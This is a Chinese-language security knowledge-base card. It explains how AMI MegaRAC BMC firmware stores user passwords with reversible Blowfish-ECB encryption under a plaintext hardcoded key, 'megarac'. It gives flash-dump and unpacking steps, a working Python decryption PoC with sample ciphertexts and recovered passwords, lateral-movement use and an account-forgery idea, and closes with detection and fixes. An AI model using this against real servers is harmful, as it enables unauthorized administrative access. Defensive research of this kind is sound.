---
id: iot-hardware-bmc-userencpswd-blowfish-ecb-hardcoded-key-decrypt
title: BMC 存储口令离线解密：UserEncPswd.ini 的 EncryptedPswd 为 Blowfish-ECB 密文，密钥 megarac 明文存于 /conf/pwdEncKey，固件到手即可还原全部本地账号明文
type: scenario
domain: iot
path: iot/hardware
technique: bmc-userencpswd-blowfish-ecb-hardcoded-key-decrypt
tags:
- iot
- bmc
- firmware
- credential-recovery
- blowfish
- ecb
- hardcoded-key
- megarac
- config-decryption
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V991
  verified_at: '2026-11-21T16:39:19+08:00'
  notes: 已对照原文与图片核对：/conf/BMC1/UserEncPswd.ini 的EncryptedPswd字段、libipmi_helper.so.2.4.0定位到libipmiamioempwdenc.so.2.1.0 DecryptPassword、j_blowfishInit/j_blowfishDecryptPacket与8字节零填充(v10 & 7)、未见IV故判ECB、setEncryptKey fopen /conf/pwdEncKey写入megarac、pyblowfish解密输出admin/sysadmin123/空/0000000/superuser均与卡一致；反向伪造变体已在卡中标未验证，不构成误导。dedup仅自身命中，AudioCodes DES3/Tapo DES-ECB/AES-ECB为不同算法与密钥来源，不删除。原文未给CVE/受影响版本，不设版本
url: /docs/iot/hardware/iot-hardware-bmc-userencpswd-blowfish-ecb-hardcoded-key-decrypt/
draft: false
kb_aliases:
- EncryptedPswd 解密
- libipmiamioempwdenc 密码解密
- pwdEncKey 硬编码密钥
- megarac Blowfish 解密
- BMC 用户口令恢复
- UserEncPswd.ini
- MegaRAC 密码可逆存储
---

## 一句话结论

广达/AMI MegaRAC BMC 把本地用户口令用 Blowfish-ECB 加密后以 Base64 存进 `/conf/BMC1/UserEncPswd.ini`（`EncryptedPswd`），而对称密钥以明文写在同文件系统的 `/conf/pwdEncKey` 里、值为产品名 `megarac`；因此只要拿到 BMC 固件/Flash dump（或已有任意文件读取/命令执行），就能离线解密还原 admin、sysadmin123、superuser 等全部本地账号明文口令。

## 原理

- 嵌入式设备常见的"可逆口令混淆"：不存哈希而存对称加密结果，密钥硬编码/明文落盘，等价于 Cisco type 7 password——解密算法与密钥都在设备上，任何能读文件的人都能还原明文。
- 原文链路：`/conf/BMC1/UserEncPswd.ini` 中每个账号段形如 `[EncryptedUserPswdConfig/EncryptedUserInfo/<id>]`，字段 `EncryptedPswd=<Base64>`（部分为空或 `AAAA...` 占位）。跟踪 `EncryptedPswd` 处理逻辑，确认在 `libipmi_helper.so.2.4.0`，核心实现位于 `libipmiamioempwdenc.so.2.1.0` 的 `DecryptPassword`：先按 8 字节分组做零填充（`v10 & 7` 补齐），`j_blowfishInit(key, keylen)` 初始化后调 `j_blowfishDecryptPacket` 解整包，底层是 `libblowfish.so`。
- 密钥由 `SetEncryptKey` 写入/读取 `/conf/pwdEncKey`（`fopen("/conf/pwdEncKey","w")` + `fputs`），实际文件内容就是 `megarac`（MegaRAC 产品名）。加解密两端共用该文件，说明是固定密钥而非每设备随机。
- 逆向中未发现 IV 的传入/使用，且密文按 8 字节块独立处理，判定为 ECB 模式：相同明文块得到相同密文块。解出的多组口令尾部都带同一段零填充密文块 `...\xb2\xb9\x0fcha\x95\xe9`，正是"零块 → 固定密文块"的 ECB 特征，反向印证模式判断。
- 危害成立的关键：BMC 本地账号口令常与 IPMI/SSH/Web 管理面复用，且服务器 BMC 口令常被多机复用；固件泄露（厂商流出、备份、OTA 包、物理 dump）或一次低权限文件读取即可批量得到管理员口令。

## 触发条件

- 能获得 BMC 的文件系统内容之一：SPI Flash dump（如 `socflash_64.exe -b dump.bin` 直接读出整片 Flash）、固件升级包/备份镜像经 binwalk 解包出的 cramfs/jffs2，或设备上的任意文件读取/命令执行。
- 目标为使用 AMI MegaRAC 方案且口令加密实现为 `libipmiamioempwdenc.so` + `libblowfish.so` 的 BMC（原文为广达服务器主板；其他 OEM 若复用该库同理）。
- 配置中至少一个账号的 `EncryptedPswd` 非空。

## 利用步骤

1. 取得固件：物理/工具 dump SPI Flash，或获得固件镜像；`binwalk -e` 解出文件系统（原文为 cramfs 根文件系统 + jffs2 配置）。
2. 读取 `/conf/BMC1/UserEncPswd.ini`，抄出各 `EncryptedPswd` 的 Base64 值；同时 `cat /conf/pwdEncKey` 确认密钥（`megarac`）。
3. 用 pyblowfish 做 Base64 解码 + Blowfish ECB 解密，去除零填充即得明文：
   ```python
   import blowfish, base64
   def decrypt(ct_b64):
       cipher = blowfish.Cipher(b"megarac")
       return b"".join(cipher.decrypt_ecb(base64.b64decode(ct_b64)))
   ```
4. 用还原出的账号口令去登录 BMC Web/SSH，或作为 IPMI 凭据横向（服务器 BMC 口令复用场景）。
5. 若解析逻辑不明，可在 IDA 中从字符串 `EncryptedPswd`/`DecryptPassword` 入手，跟到 `libipmiamioempwdenc.so` 与 `libblowfish.so` 确认密钥来源与模式，再用同法解密。

## PoC

```python
import blowfish
import base64

data = [
    b"jT+Yah6ySlTO9NOzIXxkogAAAAAAAAAA",
    b"OY7fIRe9fsQkinACXfgmUQAAAAAAAAAA",
    b"zvTTsyF8ZKLO9NOzIXxkogAAAAAAAAAA",
    b"f23Dq/SFBErO9NOzIXxkogAAAAAAAAAA",
    b"masB7IKqyJ1+7HMeU4vo9wAAAAAAAAAA",
]

def decrypt(cipherText):
    cipher = blowfish.Cipher(b"megarac")
    decrypted = b"".join(cipher.decrypt_ecb(base64.b64decode(cipherText)))
    return decrypted

for i in data:
    print(decrypt(i))
```

输出（去零填充后）依次为 `admin`、`sysadmin123`、空、`0000000`、`superuser`。

## 变体与关联

- 变体：同一机制可反向用于伪造——用 `megarac` 加密任意口令写回 `UserEncPswd.ini`/配置分区，重启后创建已知口令的管理员账号；原文未演示，属由可逆性推出的扩展用法（未验证，谨慎使用）。
- 变体：不同 MegaRAC/广达固件版本密钥可能不同，应以目标固件中 `/conf/pwdEncKey` 的实际值为准，不要硬套 `megarac`。
- 关联：[[iot-hardware-tapo-config-des-ecb-model-version-hash-key]]（同为固件配置离线解密，密钥由型号字符串派生而非明文文件）、[[iot-protocol-ipmi-rakp-hash-disclosure]]（远程 IPMI 拿哈希离线爆破，本卡为拿到文件后的直接可逆解密，二者都指向 BMC 凭据恢复）。
- 边界：原文未标注 CVE 与固件版本区间；本手法需要先获得固件/文件访问，单靠网络无法直接利用。

## 检测与防御

- 检测：固件/配置包中出现 `/conf/pwdEncKey` 明文密钥与 `UserEncPswd.ini` 可逆密文；BMC 出网或异常文件读取；同一批服务器 BMC 口令与固件泄露事件关联的复用登录。
- 修复：口令存储改为带盐的强哈希（如 bcrypt/PBKDF2），不要使用可逆对称加密；如必须加密，密钥不得与密文同盘明文存放，改为每设备唯一密钥并存入 TPM/安全区。
- 加固：BMC 固件签名与加密发布，限制调试口/烧录接口物理接触；固件一旦外泄视为全部本地口令泄露，立即轮换 BMC/IPMI/SSH/Web 凭据并排查口令复用；BMC 管理网隔离。
